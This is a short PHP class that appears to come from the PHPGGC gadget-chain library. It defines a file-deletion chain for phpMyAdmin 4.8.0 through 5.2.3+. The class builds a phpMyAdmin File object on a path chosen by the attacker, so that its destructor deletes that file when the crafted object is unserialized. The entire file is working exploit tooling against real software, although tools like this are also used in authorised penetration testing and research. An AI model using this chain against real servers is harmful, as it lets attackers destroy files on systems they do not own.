<?php

namespace GadgetChain\PhpMyAdmin;

class FD1 extends \PHPGGC\GadgetChain\FileDelete
{
    public static $version = '4.8.0 <= 5.2.3+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';

    public function generate(array $parameters)
    {
        return new \PhpMyAdmin\File($parameters['remote_path']);
    }
}
